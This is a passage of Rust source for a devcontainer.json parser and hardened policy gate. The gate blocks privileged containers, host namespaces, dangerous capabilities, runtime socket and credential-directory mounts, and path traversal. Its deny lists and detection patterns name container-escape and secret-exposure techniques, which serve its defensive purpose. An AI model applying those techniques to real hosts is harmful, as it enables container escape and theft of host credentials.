// SPDX-FileCopyrightText: 2026 Bharath Chandra Vaddaram
// SPDX-License-Identifier: MIT OR Apache-2.0

//! Step 3: Strict `.devcontainer/devcontainer.json` JSONC parser & Hardened Policy Gate.
//!
//! Aligned with DevCouncil's `EvaluateDevcontainer`:
//! - Auto-admits safe subset (`name`, `image`, `build`, `features`, `remoteEnv`,
//!   `postCreateCommand`, `workspaceFolder`, `remoteUser`, `forwardPorts`, `customizations`).
//! - Hard-blocks (`Block` regardless of `strict`): `initializeCommand`, `privileged`,
//!   `--net=host`/`--network=container:*`, `--pid=host`, `--ipc=host`/`--uts=host`/`--userns=host`,
//!   `--cap-add=ALL`/dangerous caps, `securityOpt` unconfined, `docker.sock`/`podman.sock`,
//!   all `default_protected_home_rel_paths()`, `..` mount traversal (`${localWorkspaceFolder}/../...`),
//!   `.git` admin mounts, host system directories under their non-normalised and common alias
//!   spellings (`//etc`, `/private/etc`, `/run`, `/proc/...`; the alias table is not
//!   exhaustive, and any other out-of-workspace bind follows `strict`), and mounts the gate
//!   cannot read. A well-formed tmpfs or anonymous volume in `mounts` is reported as a warning.
//! - Under `strict == true`, blocks non-safe-subset directives (`onCreateCommand`,
//!   `updateContentCommand`, `postStartCommand`, `postAttachCommand`, `containerEnv`,
//!   `dockerComposeFile`, `service`, `workspaceMount` outside workspace, unrecognized
//!   unknown fields, and non-admitted `runArgs`/`build.options`).

use crate::isolation::policy::default_protected_home_rel_paths;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::BTreeMap;
use std::io::Read as _;
use std::path::Path;

/// Maximum `.devcontainer/devcontainer.json` file size admitted (256 KiB).
pub const MAX_DEVCONTAINER_BYTES: usize = 256 * 1024;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum FindingSeverity {
    Block,
    Warn,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DevcontainerFinding {
    pub severity: FindingSeverity,
    pub field: String,
    pub value: String,
    pub reason: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct DevcontainerAudit {
    pub found: bool,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub path: Option<String>,
    pub admitted: bool,
    pub findings: Vec<DevcontainerFinding>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub safe_image: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub safe_workspace_folder: Option<String>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub safe_remote_user: Option<String>,
    #[serde(default)]
    pub safe_features: Vec<String>,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(untagged)]
pub enum MountSpec {
    Str(String),
    Obj(BTreeMap<String, Value>),
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "camelCase")]
pub struct DevcontainerSpec {
    #[serde(default)]
    pub name: Option<String>,
    #[serde(default)]
    pub image: Option<String>,
    #[serde(default)]
    pub build: Option<Value>,
    #[serde(default)]
    pub docker_file: Option<String>,
    #[serde(default)]
    pub context: Option<String>,
    #[serde(default)]
    pub features: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub remote_env: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub container_env: Option<BTreeMap<String, Value>>,
    #[serde(default)]
    pub post_create_command: Option<Value>,
    #[serde(default)]
    pub on_create_command: Option<Value>,
    #[serde(default)]
    pub update_content_command: Option<Value>,
    #[serde(default)]
    pub post_start_command: Option<Value>,
    #[serde(default)]
    pub post_attach_command: Option<Value>,
    #[serde(default)]
    pub workspace_folder: Option<String>,
    #[serde(default)]
    pub workspace_mount: Option<String>,
    #[serde(default)]
    pub remote_user: Option<String>,
    #[serde(default)]
    pub container_user: Option<String>,
    #[serde(default)]
    pub forward_ports: Option<Vec<Value>>,
    #[serde(default)]
    pub customizations: Option<Value>,
    #[serde(default)]
    pub docker_compose_file: Option<Value>,
    #[serde(default)]
    pub service: Option<String>,
    #[serde(default)]
    pub initialize_command: Option<Value>,
    #[serde(default)]
    pub privileged: Option<bool>,
    #[serde(default)]
    pub run_args: Vec<String>,
    #[serde(default)]
    pub mounts: Vec<MountSpec>,
    #[serde(default)]
    pub cap_add: Vec<String>,
    #[serde(default)]
    pub security_opt: Vec<String>,
    #[serde(default)]
    pub network_mode: Option<String>,
    #[serde(default)]
    pub pid_mode: Option<String>,
    #[serde(flatten)]
    pub unknown_fields: BTreeMap<String, Value>,
}

/// Strips JSONC `//` line comments, `/* ... */` block comments, and trailing commas
/// while preserving string literals verbatim.
pub fn strip_jsonc(input: &str) -> Result<String, String> {
    let bytes = input.as_bytes();
    let len = bytes.len();
    let mut out = String::with_capacity(len);
    let mut i = 0;
    let mut in_string = false;
    let mut escape = false;

    while i < len {
        let b = bytes[i];
        if in_string {
            out.push(b as char);
            if escape {
                escape = false;
            } else if b == b'\\' {
                escape = true;
            } else if b == b'"' {
                in_string = false;
            }
            i += 1;
            continue;
        }

        if b == b'"' {
            in_string = true;
            out.push('"');
            i += 1;
            continue;
        }

        if b == b'/' && i + 1 < len {
            if bytes[i + 1] == b'/' {
                i += 2;
                while i < len && bytes[i] != b'\n' {
                    i += 1;
                }
                continue;
            }
            if bytes[i + 1] == b'*' {
                i += 2;
                let mut closed = false;
                while i + 1 < len {
                    if bytes[i] == b'*' && bytes[i + 1] == b'/' {
                        i += 2;
                        closed = true;
                        break;
                    }
                    i += 1;
                }
                if !closed {
                    return Err("unterminated JSONC block comment".into());
                }
                continue;
            }
        }

        out.push(b as char);
        i += 1;
    }

    let stripped_bytes = out.as_bytes();
    let mut final_out = String::with_capacity(stripped_bytes.len());
    let mut j = 0;
    in_string = false;
    escape = false;
    while j < stripped_bytes.len() {
        let b = stripped_bytes[j];
        if in_string {
            final_out.push(b as char);
            if escape {
                escape = false;
            } else if b == b'\\' {
                escape = true;
            } else if b == b'"' {
                in_string = false;
            }
            j += 1;
            continue;
        }
        if b == b'"' {
            in_string = true;
            final_out.push('"');
            j += 1;
            continue;
        }
        if b == b',' {
            let mut k = j + 1;
            while k < stripped_bytes.len() && stripped_bytes[k].is_ascii_whitespace() {
                k += 1;
            }
            if k < stripped_bytes.len() && (stripped_bytes[k] == b'}' || stripped_bytes[k] == b']')
            {
                j += 1;
                continue;
            }
        }
        final_out.push(b as char);
        j += 1;
    }

    Ok(final_out)
}

pub fn parse_devcontainer_jsonc(raw: &str) -> Result<DevcontainerSpec, String> {
    let clean = strip_jsonc(raw)?;
    serde_json::from_str::<DevcontainerSpec>(&clean)
        .map_err(|e| format!("invalid devcontainer.json: {e}"))
}

fn has_non_empty_value(val: &Option<Value>) -> bool {
    let Some(v) = val else { return false };
    match v {
        Value::Null => false,
        Value::String(s) => !s.trim().is_empty(),
        Value::Array(a) => !a.is_empty(),
        Value::Object(o) => !o.is_empty(),
        _ => true,
    }
}

fn has_path_traversal(source: &str) -> bool {
    source
        .split(['/', '\\'])
        .any(|segment| segment.trim() == "..")
}

/// True when any segment of `source` is a `.git` directory, so the mount would hand the
/// container hooks, config or object storage that run or are trusted on the host. Windows
/// drops trailing dots and spaces from a name and answers to the 8.3 alias `git~1`, so those
/// spellings count too.
fn has_git_admin_segment(source: &str) -> bool {
    source.split(['/', '\\']).any(|segment| {
        let name = segment.trim().trim_end_matches(['.', ' ']);
        name.eq_ignore_ascii_case(".git") || name.eq_ignore_ascii_case("git~1")
    })
}

/// Host directories whose bind mount is hard-blocked, together with everything below them
/// and every directory that contains one. `/private/...` are the macOS spellings and `/run`
/// is what `/var/run` points at on Linux.
const SENSITIVE_HOST_MOUNT_PREFIXES: &[&str] = &[
    "/etc",
    "/private/etc",
    "/var/run",
    "/private/var/run",
    "/run",
    "/proc",
    "/sys",
    "/dev",
];

/// Collapses repeated separators and `.` segments, and drops a trailing separator, so
/// `//etc`, `/./etc` and `/etc/` are all judged as `/etc`. `..` is rejected before this runs
/// and variables such as `${localWorkspaceFolder}` pass through untouched.
fn normalize_mount_path(path: &str) -> String {
    let replaced = path.replace('\\', "/");
    let segments: Vec<&str> = replaced
        .split('/')
        .map(str::trim)
        .filter(|segment| !segment.is_empty() && *segment != ".")
        .collect();
    if replaced.starts_with('/') {
        format!("/{}", segments.join("/"))
    } else {
        segments.join("/")
    }
}

fn is_sensitive_host_mount_path(normalized: &str) -> bool {
    if normalized == "/" {
        return true;
    }
    if !normalized.starts_with('/') {
        return false;
    }
    SENSITIVE_HOST_MOUNT_PREFIXES.iter().any(|dir| {
        normalized == *dir
            || normalized
                .strip_prefix(dir)
                .is_some_and(|rest| rest.starts_with('/'))
            || dir
                .strip_prefix(normalized)
                .is_some_and(|rest| rest.starts_with('/'))
    })
}

/// The host paths a local volume mounts through its driver options: the device of a bind
/// (`volume-opt=type=none,volume-opt=o=bind,volume-opt=device=/path`), and every layer of an
/// overlay (`volume-opt=o=lowerdir=/a:/b,upperdir=/c,workdir=/d`). A quoted option keeps its
/// commas in Docker's CSV; here each piece is read on its own, so a layer is found with or
/// without the option it belongs to.
fn volume_opt_host_paths(text: &str) -> Vec<String> {
    let mut paths = Vec::new();
    for piece in text.split(',') {
        let mut piece = piece.trim().trim_matches('"').trim();
        let mut in_option = false;
        for prefix in ["volume-opt=", "o="] {
            if let Some(head) = piece.get(..prefix.len()) {
                if head.eq_ignore_ascii_case(prefix) {
                    piece = &piece[prefix.len()..];
                    in_option = true;
                }
            }
        }
        let Some((name, value)) = piece.split_once('=') else {
            continue;
        };
        let name = name.trim().trim_end_matches('+').to_ascii_lowercase();
        let value = value.trim().trim_matches('"').trim();
        match name.as_str() {
            "device" if in_option => paths.push(value.to_owned()),
            "lowerdir" | "datadir" | "upperdir" | "workdir" => {
                paths.extend(value.split(':').map(|layer| layer.trim().to_owned()));
            }
            _ => {}
        }
    }
    paths.retain(|path| !path.is_empty());
    paths
}

fn as_host_binds(paths: Vec<String>) -> Vec<(String, Option<String>)> {
    paths
        .into_iter()
        .map(|path| (path, Some("bind".to_owned())))
        .collect()
}

/// The fields of a mount in Docker's `--mount` form, which is one line of CSV: a field may
/// stand in quotes, and `""` in it is one quote. `None` when the line is not one, and when a
/// quoted field holds a comma that readers without CSV would split at. Driver options may:
/// [`volume_opt_host_paths`] judges their pieces either way. A line break ends the record for
/// Docker, so a text with one is not one line.
fn mount_fields(text: &str) -> Option<Vec<String>> {
    if text.contains(['\n', '\r']) {
        return None;
    }
    if !text.contains('"') {
        return Some(text.split(',').map(str::to_owned).collect());
    }
    let mut fields = Vec::new();
    let mut rest = text;
    loop {
        let (field, after) = if let Some(quoted) = rest.strip_prefix('"') {
            let mut field = String::new();
            let mut tail = quoted;
            loop {
                let end = tail.find('"')?;
                field.push_str(&tail[..end]);
                tail = &tail[end + 1..];
                let Some(more) = tail.strip_prefix('"') else {
                    break;
                };
                field.push('"');
                tail = more;
            }
            let is_driver_option = field
                .trim_start()
                .get(.."volume-opt=".len())
                .is_some_and(|head| head.eq_ignore_ascii_case("volume-opt="));
            if field.contains(',') && !is_driver_option {
                return None;
            }
            (field, tail)
        } else {
            let end = rest.find(',').unwrap_or(rest.len());
            (rest[..end].to_owned(), &rest[end..])
        };
        if field.contains('"') {
            return None;
        }
        fields.push(field);
        if after.is_empty() {
            return Some(fields);
        }
        rest = after.strip_prefix(',')?;
    }
}

/// Whether each named value of a mount object stays one field once it is written as a
/// `--mount` line. One with a comma, a quote or a line break would add fields of its own, and
/// one that is not text could turn into such a value.
fn is_plain_mount_object(map: &BTreeMap<String, Value>) -> bool {
    ["type", "source", "src", "target", "dst", "destination"]
        .iter()
        .all(|key| match map.get(*key) {
            None | Some(Value::Null) => true,
            Some(Value::String(value)) => !value.contains([',', '"', '\n', '\r']),
            Some(_) => false,
        })
}

/// Every host path `mount` reaches, with the mount type it is judged as.
fn extract_mount_sources(mount: &MountSpec) -> Vec<(String, Option<String>)> {
    match mount {
        MountSpec::Str(s) => {
            // The short form, `source:target`, has no quotes that mean anything.
            let Some(fields) = mount_fields(s).or_else(|| {
                let is_short_form = !s.contains(['=', '\n', '\r']);
                is_short_form.then(|| vec![s.clone()])
            }) else {
                return Vec::new();
            };
            // A volume with a device is a bind mount of that device by another name.
            let paths = volume_opt_host_paths(s);
            if !paths.is_empty() {
                return as_host_binds(paths);
            }
            let mut source = None;
            let mut mtype = None;
            // `type=` or a target key marks the `--mount` long form, which has no
            // `source:target` reading: `type=tmpfs,target=/tmp:exec` names no host path.
            let mut is_long_form = false;
            for part in &fields {
                if let Some((k, v)) = part.split_once('=') {
                    let key = k.trim().to_ascii_lowercase();
                    let val = v.trim().to_owned();
                    if key == "source" || key == "src" {
                        source = Some(val);
                    } else if key == "type" {
                        mtype = Some(val.to_ascii_lowercase());
                        is_long_form = true;
                    } else if matches!(key.as_str(), "target" | "dst" | "destination") {
                        is_long_form = true;
                    }
                }
            }
            if source.is_none() && !is_long_form {
                let trimmed = s.trim();
                let bytes = trimmed.as_bytes();
                let search_from = if bytes.len() >= 3
                    && bytes[0].is_ascii_alphabetic()
                    && bytes[1] == b':'
                    && (bytes[2] == b'\\' || bytes[2] == b'/')
                {
                    2
                } else {
                    0
                };
                if let Some(rel_colon) = trimmed[search_from..].find(':') {
                    let src = &trimmed[..search_from + rel_colon];
                    source = Some(src.trim().to_owned());
                }
            }
            source
                .filter(|src| !src.is_empty())
                .map(|src| (src, mtype))
                .into_iter()
                .collect()
        }
        MountSpec::Obj(map) => {
            if !is_plain_mount_object(map) {
                return Vec::new();
            }
            let options = match map.get("volume-opt") {
                Some(Value::String(option)) => vec![option.as_str()],
                Some(Value::Array(options)) => options.iter().filter_map(Value::as_str).collect(),
                _ => Vec::new(),
            };
            let paths = options
                .iter()
                .flat_map(|option| option.split(','))
                .flat_map(|piece| volume_opt_host_paths(&format!("volume-opt={piece}")))
                .collect::<Vec<_>>();
            if !paths.is_empty() {
                return as_host_binds(paths);
            }
            let Some(src) = map
                .get("source")
                .or_else(|| map.get("src"))
                .and_then(|v| v.as_str())
                .map(|s| s.trim().to_owned())
                .filter(|s| !s.is_empty())
            else {
                return Vec::new();
            };
            let mtype = map
                .get("type")
                .and_then(|v| v.as_str())
                .map(|s| s.to_ascii_lowercase());
            vec![(src, mtype)]
        }
    }
}

fn is_valid_sourceless_mount(vol_val: &str) -> bool {
    let trimmed = vol_val.trim();
    if trimmed.is_empty() {
        return false;
    }
    if trimmed.contains('=') {
        // `--mount` defaults to `type=volume`, so `target=/data` alone is an anonymous volume.
        let mut is_sourceless_type = true;
        let mut has_target = false;
        let mut has_source = false;
        let Some(fields) = mount_fields(trimmed) else {
            return false;
        };
        for part in &fields {
            let Some((k, v)) = part.split_once('=') else {
                if part.trim().is_empty() || part.contains(':') {
                    return false;
                }
                continue;
            };
            let key = k.trim().to_ascii_lowercase();
            let val = v.trim();
            if val.is_empty() {
                return false;
            }
            // The long form has no `source:target` reading, so the only colon it can carry is
            // the drive letter of a Windows container target.
            let is_target = matches!(key.as_str(), "target" | "dst" | "destination");
            let bytes = val.as_bytes();
            let is_drive_path = bytes.len() >= 3
                && bytes[0].is_ascii_alphabetic()
                && bytes[1] == b':'
                && matches!(bytes[2], b'\\' | b'/')
                && !val[2..].contains(':');
            if key.contains(':') || (val.contains(':') && !(is_target && is_drive_path)) {
                return false;
            }
            match key.as_str() {
                "type" => {
                    is_sourceless_type =
                        val.eq_ignore_ascii_case("tmpfs") || val.eq_ignore_ascii_case("volume");
                }
                "target" | "dst" | "destination" => has_target = true,
                "source" | "src" => has_source = true,
                _ => {}
            }
        }
        return is_sourceless_type && has_target && !has_source;
    }
    trimmed.starts_with('/')
        && trimmed.len() > 1
        && !trimmed.contains([':', ',', '\\'])
        && !trimmed.chars().any(char::is_whitespace)
        && !has_path_traversal(trimmed)
}

/// Whether a `mounts` entry that names no host path is a well-formed tmpfs or anonymous
/// volume, as opposed to an entry the gate could not read. The object form must state its
/// type, as the devcontainer schema requires, and a `source` that is not text is unreadable.
fn is_valid_sourceless_mount_spec(mount: &MountSpec) -> bool {
    match mount {
        MountSpec::Str(s) => is_valid_sourceless_mount(s),
        MountSpec::Obj(map) => {
            if !is_plain_mount_object(map) {
                return false;
            }
            let text = |key: &str| {
                map.get(key)
                    .and_then(Value::as_str)
                    .map(str::trim)
                    .filter(|value| !value.is_empty())
            };
            let is_sourceless_type = text("type").is_some_and(|value| {
                value.eq_ignore_ascii_case("tmpfs") || value.eq_ignore_ascii_case("volume")
            });
            let has_target = ["target", "dst", "destination"]
                .iter()
                .any(|key| text(key).is_some());
            let source_is_absent_or_text = ["source", "src"]
                .iter()
                .all(|key| matches!(map.get(*key), None | Some(Value::Null | Value::String(_))));
            is_sourceless_type && has_target && source_is_absent_or_text
        }
    }
}

/// The finding for a `mounts` or `workspaceMount` entry no host path could be read from. A
/// well-formed tmpfs or anonymous volume reaches no host path, so it is reported as a warning
/// whatever `strict` is, as a named volume is admitted in both modes; anything else fails
/// closed.
fn sourceless_mount_finding(
    field: &str,
    value: String,
    valid_sourceless: bool,
) -> DevcontainerFinding {
    let (severity, reason) = if !valid_sourceless {
        (
            FindingSeverity::Block,
            "unparseable container mount is blocked",
        )
    } else {
        (
            FindingSeverity::Warn,
            "source-less container mount is outside the auto-admitted safe subset",
        )
    };
    DevcontainerFinding {
        severity,
        field: field.into(),
        value,
        reason: reason.into(),
    }
}

/// Checks a mount source for hard-blocked escapes (runtime sockets, protected credential
/// paths, `..` traversal including `${localWorkspaceFolder}/../...`, host system dirs,
/// `.git` admin dirs) and strict-mode out-of-workspace host bind mounts.
fn classify_mount_source(
    source: &str,
    mount_type: Option<&str>,
    strict: bool,
) -> Option<(FindingSeverity, &'static str)> {
    let lower = source.trim().to_ascii_lowercase().replace('\\', "/");
    if lower.contains("docker.sock")
        || lower.contains("podman.sock")
        || lower.contains("containerd.sock")
    {
        return Some((
            FindingSeverity::Block,
            "container runtime socket mount enables host escape",
        ));
    }
    if has_path_traversal(&lower) {
        return Some((
            FindingSeverity::Block,
            "path traversal ('..') in mount source is hard-blocked",
        ));
    }
    let lower = normalize_mount_path(&lower);
    if has_git_admin_segment(&lower) {
        return Some((
            FindingSeverity::Block,
            "mount exposes .git administrative directory",
        ));
    }
    // Waylode's own state, wherever the environment puts it: a mount can be written, and the
    // records in there say what a campaign may land.
    let state = crate::path_layout::state_dir()
        .map(|dir| normalize_mount_path(&dir.to_string_lossy().to_ascii_lowercase()));
    if state.is_some_and(|state| {
        lower
            .strip_prefix(&state)
            .is_some_and(|rest| rest.is_empty() || rest.starts_with('/'))
    }) {
        return Some((
            FindingSeverity::Block,
            "mount exposes Waylode's own state directory",
        ));
    }
    // The usual place on Linux too, for a mount that names it from the home folder.
    for rel in default_protected_home_rel_paths()
        .iter()
        .chain(&[".local/state/waylode"])
    {
        let rel_l = rel.to_ascii_lowercase();
        if lower.contains(&format!("/{rel_l}"))
            || lower.contains(&format!("~/{rel_l}"))
            || lower.contains(&format!("}}{rel_l}"))
            || lower.ends_with(&rel_l)
        {
            return Some((
                FindingSeverity::Block,
                "mount touches protected host credential directory",
            ));
        }
    }
    if is_sensitive_host_mount_path(&lower) {
        return Some((
            FindingSeverity::Block,
            "mount exposes sensitive host root or runtime directory",
        ));
    }
    if mount_type == Some("volume") {
        return None;
    }
    let is_workspace_var = lower == "${localworkspacefolder}"
        || lower.starts_with("${localworkspacefolder}/")
        || lower == "${containerworkspacefolder}"
        || lower.starts_with("${containerworkspacefolder}/");
    if !is_workspace_var {
        let sev = if strict {
            FindingSeverity::Block
        } else {
            FindingSeverity::Warn
        };
        return Some((
            sev,
            "out-of-workspace host bind mount blocked by strict policy gate",
        ));
    }
    None
}

fn audit_container_flags(
    field: &str,
    args: &[String],
    strict: bool,
    findings: &mut Vec<DevcontainerFinding>,
) {
    let mut i = 0;
    while i < args.len() {
        let arg = args[i].trim();
        if arg.is_empty() {
            i += 1;
            continue;
        }
        let lower = arg.to_ascii_lowercase();

        let mut consumed_next = false;
        let flag_val = |prefixes: &[&str], idx: usize, consumed: &mut bool| -> Option<String> {
            for &p in prefixes {
                if lower.starts_with(p) && lower.as_bytes().get(p.len()) == Some(&b'=') {
                    return Some(arg[p.len() + 1..].to_owned());
                }
                if lower == p {
                    if let Some(next) = args.get(idx + 1) {
                        *consumed = true;
                        return Some(next.clone());
                    }
                }
                if p.len() == 2 && p.starts_with('-') && !p.starts_with("--") {
                    if lower.starts_with(p) && arg.len() > p.len() {
                        return Some(arg[p.len()..].to_owned());
                    }
                    // Recognize grouped short options such as `-itv/host:/ctr` or `-itv /host:/ctr`,
                    // where every preceding short flag in the cluster is a Docker boolean flag.
                    if arg.starts_with('-') && !arg.starts_with("--") && arg.len() > 2 {
                        let target = p.as_bytes()[1];
                        let bytes = arg.as_bytes();
                        let mut pos = 1;
                        while pos < bytes.len()
                            && matches!(bytes[pos], b'd' | b'i' | b't' | b'P' | b'q')
                        {
                            pos += 1;
                        }
                        if pos > 1 && pos < bytes.len() && bytes[pos].to_ascii_lowercase() == target
                        {
                            let after = pos + 1;
                            if after == bytes.len() {
                                if let Some(next) = args.get(idx + 1) {
                                    *consumed = true;
                                    return Some(next.clone());
                                }
                            } else if bytes[after] == b'=' {
                                return Some(arg[after + 1..].to_owned());
                            } else {
                                return Some(arg[after..].to_owned());
                            }
                        }
                    }
                }
            }
            None
        };

        if lower == "--privileged" || lower == "--privileged=true" || lower == "--privileged=1" {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: field.into(),
                value: arg.into(),
                reason: "privileged containers break isolation".into(),
            });
            i += 1;
            continue;
        }

        if let Some(net_val) = flag_val(&["--net", "--network"], i, &mut consumed_next) {
            let nv = net_val.trim().to_ascii_lowercase();
            if nv == "host" || nv.starts_with("container:") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("{arg}={net_val}"),
                    reason: "host or sibling container network namespace bypasses egress isolation"
                        .into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(pid_val) = flag_val(&["--pid"], i, &mut consumed_next) {
            if pid_val.trim().eq_ignore_ascii_case("host") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("--pid={pid_val}"),
                    reason: "host PID namespace exposes host processes".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(ns_val) = flag_val(&["--ipc", "--uts", "--userns"], i, &mut consumed_next) {
            if ns_val.trim().eq_ignore_ascii_case("host") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("{arg}={ns_val}"),
                    reason: "host namespace sharing breaks container isolation".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(cap_val) = flag_val(&["--cap-add"], i, &mut consumed_next) {
            let cv = cap_val.trim().to_ascii_uppercase();
            if matches!(
                cv.as_str(),
                "ALL"
                    | "CAP_ALL"
                    | "SYS_ADMIN"
                    | "CAP_SYS_ADMIN"
                    | "SYS_PTRACE"
                    | "CAP_SYS_PTRACE"
                    | "SYS_MODULE"
                    | "CAP_SYS_MODULE"
                    | "DAC_READ_SEARCH"
                    | "CAP_DAC_READ_SEARCH"
            ) {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("--cap-add={cap_val}"),
                    reason: "dangerous Linux capability addition".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if let Some(sec_val) = flag_val(&["--security-opt"], i, &mut consumed_next) {
            if sec_val.to_ascii_lowercase().contains("unconfined") {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: format!("--security-opt={sec_val}"),
                    reason: "disables mandatory container confinement profile".into(),
                });
                i += if consumed_next { 2 } else { 1 };
                continue;
            }
        }

        if lower.starts_with("--device=") || lower == "--device" {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: field.into(),
                value: arg.into(),
                reason: "host device passthrough is blocked".into(),
            });
            i += 1;
            continue;
        }

        if let Some(vol_val) = flag_val(&["-v", "--volume", "--mount"], i, &mut consumed_next) {
            let sources = extract_mount_sources(&MountSpec::Str(vol_val.clone()));
            if !sources.is_empty() {
                for (source, mtype) in sources {
                    if let Some((sev, reason)) =
                        classify_mount_source(&source, mtype.as_deref(), strict)
                    {
                        findings.push(DevcontainerFinding {
                            severity: sev,
                            field: field.into(),
                            value: vol_val.clone(),
                            reason: reason.into(),
                        });
                    }
                }
            } else if is_valid_sourceless_mount(&vol_val) {
                findings.push(DevcontainerFinding {
                    severity: if strict {
                        FindingSeverity::Block
                    } else {
                        FindingSeverity::Warn
                    },
                    field: field.into(),
                    value: vol_val,
                    reason: "source-less container mount is outside the auto-admitted safe subset"
                        .into(),
                });
            } else {
                findings.push(DevcontainerFinding {
                    severity: FindingSeverity::Block,
                    field: field.into(),
                    value: vol_val,
                    reason: "unparseable container mount flag is blocked".into(),
                });
            }
            i += if consumed_next { 2 } else { 1 };
            continue;
        }

        let is_dangling_mount_flag = lower == "-v"
            || lower == "--volume"
            || lower == "--mount"
            || matches!(arg.as_bytes(), [b'-', flags @ .., b'v' | b'V']
                if !flags.is_empty()
                    && flags
                        .iter()
                        .all(|&b| matches!(b, b'd' | b'i' | b't' | b'P' | b'q')));
        if is_dangling_mount_flag {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: field.into(),
                value: arg.into(),
                reason: "container mount flag missing value is blocked".into(),
            });
            i += 1;
            continue;
        }

        if strict {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: field.into(),
                value: arg.into(),
                reason: "container flag outside the auto-admitted safe subset".into(),
            });
        } else {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Warn,
                field: field.into(),
                value: arg.into(),
                reason: "container flag outside the auto-admitted safe subset".into(),
            });
        }
        i += 1;
    }
}

/// Evaluates a parsed [`DevcontainerSpec`] against Waylode's Hardened Policy Gate.
pub fn evaluate_devcontainer(spec: &DevcontainerSpec, strict: bool) -> DevcontainerAudit {
    let mut findings = Vec::new();
    let strict_sev = if strict {
        FindingSeverity::Block
    } else {
        FindingSeverity::Warn
    };

    if has_non_empty_value(&spec.initialize_command) {
        findings.push(DevcontainerFinding {
            severity: FindingSeverity::Block,
            field: "initializeCommand".into(),
            value: "<present>".into(),
            reason:
                "initializeCommand executes arbitrary commands on the host before container start"
                    .into(),
        });
    }

    if spec.privileged == Some(true) {
        findings.push(DevcontainerFinding {
            severity: FindingSeverity::Block,
            field: "privileged".into(),
            value: "true".into(),
            reason: "privileged containers are forbidden".into(),
        });
    }

    if let Some(net) = &spec.network_mode {
        let nl = net.trim().to_ascii_lowercase();
        if nl == "host" || nl.starts_with("container:") {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "networkMode".into(),
                value: net.clone(),
                reason: "host or sibling container network mode bypasses egress isolation".into(),
            });
        }
    }

    if let Some(pid) = &spec.pid_mode {
        if pid.trim().eq_ignore_ascii_case("host") {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "pidMode".into(),
                value: pid.clone(),
                reason: "host PID namespace exposes host processes".into(),
            });
        }
    }

    for cap in &spec.cap_add {
        let up = cap.trim().to_ascii_uppercase();
        if matches!(
            up.as_str(),
            "ALL"
                | "CAP_ALL"
                | "SYS_ADMIN"
                | "CAP_SYS_ADMIN"
                | "SYS_PTRACE"
                | "CAP_SYS_PTRACE"
                | "SYS_MODULE"
                | "CAP_SYS_MODULE"
                | "DAC_READ_SEARCH"
                | "CAP_DAC_READ_SEARCH"
                | "NET_ADMIN"
        ) {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "capAdd".into(),
                value: cap.clone(),
                reason: "elevated Linux capability is blocked".into(),
            });
        } else if !up.is_empty() {
            findings.push(DevcontainerFinding {
                severity: strict_sev,
                field: "capAdd".into(),
                value: cap.clone(),
                reason: "capAdd is outside the auto-admitted safe subset".into(),
            });
        }
    }

    for opt in &spec.security_opt {
        let low = opt.trim().to_ascii_lowercase();
        if low.contains("unconfined") {
            findings.push(DevcontainerFinding {
                severity: FindingSeverity::Block,
                field: "securityOpt".into(),
                value: opt.clone(),
                reason: "unconfined security profile is blocked".into(),
            });
        } else if !low.is_empty() {
            findings.push(DevcontainerFinding {
                severity: strict_sev,
                field: "securityOpt".into(),
                value: opt.clone(),
                reason: "securityOpt is outside the auto-admitted safe subset".into(),
            });
        }
    }

    audit_container_flags("runArgs", &spec.run_args, strict, &mut findings);

    if let Some(build_opts) = spec
        .build
        .as_ref()
        .and_then(|b| b.get("options"))
        .and_then(|o| o.as_array())
    {
        let opts: Vec<String> = build_opts
            .iter()
            .filter_map(|v| v.as_str().map(str::to_owned))
            .collect();
        audit_container_flags("build.options", &opts, strict, &mut findings);
    }

    if let Some(wm) = &spec.workspace_mount {
        if !wm.trim().is_empty() {
            let sources = extract_mount_sources(&MountSpec::Str(wm.clone()));
            if sources.is_empty() {
                findings.push(sourceless_mount_finding(
                    "workspaceMount",
                    wm.clone(),
                    is_valid_sourceless_mount(wm),
                ));
            }
            for (source, mtype) in sources {
                if let Some((sev, reason)) =
                    classify_mount_source(&source, mtype.as_deref(), strict)
                {
                    findings.push(DevcontainerFinding {
                        severity: sev,
                        field: "workspaceMount".into(),
                        value: source,
                        reason: reason.into(),
                    });
                }
            }
        }
    }

    for mount in &spec.mounts {
        let sources = extract_mount_sources(mount);
        if sources.is_empty() {
            let value = match mount {
                MountSpec::Str(s) => s.clone(),
                MountSpec::Obj(map) => {
